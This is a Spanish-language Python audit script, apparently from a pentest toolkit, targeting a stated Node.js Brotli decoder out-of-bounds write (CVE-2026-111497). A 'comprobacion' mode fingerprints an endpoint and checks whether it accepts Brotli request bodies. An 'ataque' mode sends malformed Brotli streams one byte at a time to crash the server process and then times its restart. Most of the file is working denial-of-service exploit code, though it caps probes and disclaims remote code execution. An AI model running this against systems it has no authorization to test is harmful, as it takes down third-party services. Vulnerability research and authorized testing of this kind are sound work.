#!/usr/bin/env python3
"""Auditoría Node2Shell (CVE-2026-111497): OOB write en el decodificador
Brotli embebido en Node.js (< 22.23.4 / 24.22.1 / 26.12.1).

Dos pasos explícitos:
  comprobacion — sin impacto: ¿el endpoint decodifica Content-Encoding: br?
  ataque       — streams Brotli malformados por trozos diminutos (el bug
                 vive en el decodificador EN STREAMING) buscando un crash
                 observable: la sonda tumba el servicio y el supervisor
                 (systemd/pm2) lo resucita ante nuestros ojos.

El RCE no se afirma: sin PoC público de grooming de heap, un crash
observable afirma «primitiva de corrupción reproducible», no shell.
"""
from i18n import t
from ui_segura import url_publica
import argparse
import socket
import ssl
import sys
import time
import urllib.parse
import urllib.request

try:
    import brotli
except ImportError:
    brotli = None

CUERPO = b"nombre=auditoria&email=auditoria@example.com"
MAX_SONDAS = 12          # techo duro de peticiones del ataque
PAUSA = 2.0              # segundos entre sondas
VENTANA_REBOOT = 60      # segundos esperando ver volver al servicio


def _req(url, cuerpo, headers, timeout=10):
    """POST devolviendo (codigo_http | 'RESET' | 'TIMEOUT')."""
    peticion = urllib.request.Request(url, data=cuerpo, headers=headers,
                                      method="POST")
    try:
        with urllib.request.urlopen(peticion, timeout=timeout) as r:
            r.read(2048)
            return r.status
    except urllib.error.HTTPError as e:
        return e.code
    except (ConnectionResetError, ConnectionAbortedError,
            http.client.RemoteDisconnected, BrokenPipeError):
        return "RESET"
    except socket.timeout:
        return "TIMEOUT"
    except ssl.SSLError:
        return "SSLERR"
    except OSError:
        return "RESET"


import http.client  # noqa: E402  (necesario para RemoteDisconnected arriba)


def _post_br(url, stream, trozo=None):
    """POST con Content-Encoding: br; trozo=N manda el cuerpo en chunked
    de N bytes (estresa el camino de decodificado en streaming)."""
    if trozo is None:
        return _req(url, stream, {"Content-Type": "application/x-www-"
                                  "form-urlencoded", "Content-Encoding": "br",
                                  "Content-Length": str(len(stream))})
    # chunked a mano: urllib no hace chunked con cuerpo incremental fácil
    u = urllib.parse.urlparse(url)
    puerto = u.port or (443 if u.scheme == "https" else 80)
    try:
        if u.scheme == "https":
            conn = http.client.HTTPSConnection(u.hostname, puerto, timeout=10)
        else:
            conn = http.client.HTTPConnection(u.hostname, puerto, timeout=10)
        conn.putrequest("POST", u.path or "/")
        conn.putheader("Content-Type", "application/x-www-form-urlencoded")
        conn.putheader("Content-Encoding", "br")
        conn.putheader("Transfer-Encoding", "chunked")
        conn.endheaders()
        for i in range(0, len(stream), trozo):
            pedazo = stream[i:i + trozo]
            conn.send(b"%x\r\n%s\r\n" % (len(pedazo), pedazo))
        conn.send(b"0\r\n\r\n")
        r = conn.getresponse()
        r.read(2048)
        conn.close()
        return r.status
    except (ConnectionResetError, ConnectionAbortedError,
            http.client.RemoteDisconnected, BrokenPipeError, OSError):
        return "RESET"
    except socket.timeout:
        return "TIMEOUT"
    except ssl.SSLError:
        return "SSLERR"


def _plano(url):
    return _req(url, CUERPO, {"Content-Type": "application/x-www-"
                              "form-urlencoded",
                              "Content-Length": str(len(CUERPO))})


def _fingerprint(url):
    """GET raiz: cabeceras que delatan Node/Express."""
    try:
        with urllib.request.urlopen(url, timeout=10) as r:
            powered = r.headers.get("X-Powered-By", "")
            ct = r.headers.get("Content-Type", "")
            return r.status, powered, ct
    except urllib.error.HTTPError as e:
        return e.code, e.headers.get("X-Powered-By", ""), \
            e.headers.get("Content-Type", "")
    except Exception as e:
        return None, "", type(e).__name__


def _valido():
    return brotli.compress(CUERPO)


def _malformados():
    """5 mutaciones deterministas y documentadas sobre un stream brotli
    REAL (no invencion de bytes): truncamientos al 10/50/90%, flip del
    ultimo byte (bits ISLAST/WBITS del cabecera) e insercion fija de
    0xff tras la cabecera. Se entregan en trozos de 1 byte para forzar
    el decodificador EN STREAMING, que es donde vive el bug."""
    import hashlib
    v = _valido()
    muts = [
        ("truncado-10pct", v[:max(1, len(v) // 10)]),
        ("truncado-50pct", v[:len(v) // 2]),
        ("truncado-90pct", v[:len(v) * 9 // 10]),
        ("flip-ultimo-byte", v[:-1] + bytes([v[-1] ^ 0xFF])),
        ("insercion-ff-offset2", v[:2] + b"\xff" + v[2:]),
    ]
    out = []
    for nombre, s in muts:
        h = hashlib.sha256(s).hexdigest()[:12]
        out.append((f"{nombre}#{h}", s, 1))
    return out


def comprobacion(url, seco):
    if seco:
        print(('Plan: ' + t('node.comprobacion.plan', 'GET de huella + POST plano + POST brotli valido al endpoint; compara codigos para ver si decodifica br (sin impacto en el objetivo)')))
        return 0
    if brotli is None:
        print((t('node.comprobacion.missing_brotli', "Error: falta el modulo python 'brotli' (pip install brotli)")),
              file=sys.stderr)
        return 2
    estado, powered, ct = _fingerprint(url)
    if estado is None:
        print((t('node.comprobacion.unresponsive', 'SERVICIO_NO_RESPONDE en {value} ({detail})', value=url_publica(url), detail=ct)))
        return 3
    print(('[i] ' + t('node.comprobacion.fingerprint', 'huella: HTTP {value} X-Powered-By={detail} Content-Type={extra}', value=estado, detail=powered or t('node.comprobacion.no_powered_by', '(ninguna)'), extra=ct)))
    base = _plano(url)
    print(('[i] ' + t('node.comprobacion.plain_post', 'POST plano -> {value}', value=base)))
    br = _post_br(url, _valido())
    print(('[i] ' + t('node.comprobacion.valid_brotli', 'POST brotli valido -> {value}', value=br)))
    trivial = _post_br(url, brotli.compress(b""))
    print(('[i] ' + t('node.comprobacion.trivial_brotli', 'POST brotli trivial -> {value}', value=trivial)))
    if br in ("RESET", "TIMEOUT") or trivial in ("RESET", "TIMEOUT"):
        print((t('node.comprobacion.service_crashed', "fase: comprobacion — VEREDICTO: EL_POST_BROTLI_TUMBO_EL_SERVICIO — ya es evidencia fuerte; pasa a 'ataque' para reproducirlo y confirmar con monitor de reinicio")))
        return 0
    if isinstance(br, str) or isinstance(trivial, str):
        print((t('node.comprobacion.network_inconclusive', 'fase: comprobacion — INCONCLUSIVE: fallo de red no clasificable (no asumir negativo por timeout)')))
        return 3
    if br // 100 == base // 100 if isinstance(base, int) else br < 500:
        print((t('node.comprobacion.brotli_exposed', "fase: comprobacion — VEREDICTO: EXPUESTO_A_BROTLI — el endpoint acepta y processa Content-Encoding: br (via de llegada de CVE-2026-111497). Ejecuta 'ataque' para la primitiva.")))
        return 0
    print((t('node.comprobacion.brotli_rejected', 'fase: comprobacion — VEREDICTO: NO_DECODIFICA_BROTLI — el endpoint rechaza Content-Encoding: br; no expuesto por la via de cuerpo de peticion (queda la via fetch(), no testeable desde fuera)')))
    return 1


def _monitor_reboot(url):
    """Tras perder el servicio: sondeo cada 5 s (timeout 3 s) hasta 60 s.
    Devuelve segundos hasta revivir o None."""
    t0 = time.time()
    while time.time() - t0 < VENTANA_REBOOT:
        time.sleep(5)
        u = urllib.parse.urlparse(url)
        base = f"{u.scheme}://{u.netloc}/"
        try:
            with urllib.request.urlopen(base, timeout=3) as rr:
                rr.read(512)
        except urllib.error.HTTPError:
            pass          # cualquier respuesta HTTP = proceso vivo
        except Exception:
            continue
        return round(time.time() - t0)
    return None


def ataque(url, seco):
    if seco:
        print(('Plan: ' + t('node.ataque.plan', 'baseline de 2 POSTs validos, hasta {value} POSTs brotli malformados en trozos de 1 byte con {detail}s de pausa y chequeos de salud entre sondas; si una sonda tumba el servicio, vigilar su resurreccion hasta {extra}s (puede haber caida breve del servicio propio)', value=MAX_SONDAS, detail=PAUSA, extra=VENTANA_REBOOT)))
        return 0
    if brotli is None:
        print((t('node.ataque.missing_brotli', "Error: falta el modulo python 'brotli'")), file=sys.stderr)
        return 2
    b1, b2 = _plano(url), _plano(url)
    if b1 in ("RESET", "TIMEOUT") and b2 in ("RESET", "TIMEOUT"):
        print((t('node.ataque.already_down', 'fase: ataque — SERVICIO_YA_CAIDO_ANTES_DE_LA_SONDA (baseline {value}/{detail}): resultado no atribuible', value=b1, detail=b2)))
        return 3
    print(f"[i] baseline: {b1} / {b2}")
    sondas = 0
    app_errors = 0
    for nombre, stream, trozo in _malformados():
        for repeticion in (1, 2):
            if sondas >= MAX_SONDAS:
                break
            sondas += 1
            r = _post_br(url, stream, trozo)
            print(('[i] ' + t('node.ataque.probe', 'sonda {value} «{detail}» x{extra} -> {context}', value=sondas, detail=nombre, extra=repeticion, context=r)))
            if r in ("RESET", "TIMEOUT", "SSLERR"):
                salud = _plano(url)
                if salud in ("RESET", "TIMEOUT"):
                    print(('[i] ' + t('node.ataque.health', 'salud tras la sonda: {value} — monitor de reinicio cada 5 s hasta {detail} s...', value=salud, detail=VENTANA_REBOOT)))
                    revive = _monitor_reboot(url)
                    if revive is not None:
                        clase = ("RESTART_RAPIDO" if revive <= 15 else
                                 "RESTART_LENTO")
                        print((t('node.ataque.crash_confirmed', 'fase: ataque — VEREDICTO: CRASH_CONFIRMED ({value}, revivio a los {detail} s) — la sonda «{extra}» tumbó el proceso y el supervisor lo resucitó: primitiva de corrupción de memoria reproducible (CVE-2026-111497). El RCE exige grooming de heap no publicado.', value=clase, detail=revive, extra=nombre)))
                        return 0
                    print((t('node.ataque.not_recovered', 'fase: ataque — VEREDICTO: INCONCLUSIVE (NO_RECUPERADO en 60 s): no se puede atribuir el crash; revisa el supervisor antes de concluir')))
                    return 3
                print(('[i] ' + t('node.ataque.survived', 'el servicio aguanto (salud OK tras reset de la conexion): el reset puede ser del parser, no del proceso')))
            else:
                app_errors += 1
            time.sleep(PAUSA)
    if app_errors == sondas:
        print((t('node.ataque.app_error', 'fase: ataque — VEREDICTO: APP_ERROR — el proceso respondio a todas las sondas (aunque sea con 4xx/5xx): no hay evidencia de caida de proceso')))
        return 1
    print((t('node.ataque.primitive_not_observed', 'fase: ataque — VEREDICTO: PRIMITIVA_NO_OBSERVADA — el servicio proceso las sondas sin caer (puede estar parcheado, no decodificar en streaming, o que el crash necesite el stream exacto del PoC)')))
    return 1


def main(argv=None):
    ap = argparse.ArgumentParser(prog="extras_node.py")
    sub = ap.add_subparsers(dest="modo", required=True)
    n = sub.add_parser("node2shell")
    n.add_argument("--url", required=True,
                   help=(t('node.main.url_help', 'endpoint que procesa cuerpos (ej. https://x:3000/submit-form)')))
    n.add_argument("--accion", choices=["comprobacion", "ataque"],
                   default="comprobacion")
    n.add_argument("--dry-run", action="store_true")
    a = ap.parse_args(argv)
    if not a.url.startswith(("http://", "https://")):
        print((t('node.main.invalid_url', 'Error: --url debe empezar por http(s)://')), file=sys.stderr)
        return 2
    try:
        if a.accion == "ataque":
            return ataque(a.url, a.dry_run)
        return comprobacion(a.url, a.dry_run)
    except KeyboardInterrupt:
        print(('\n' + t('node.main.interrupted', '[interrumpido]')), file=sys.stderr)
        return 3


if __name__ == "__main__":
    sys.exit(main())
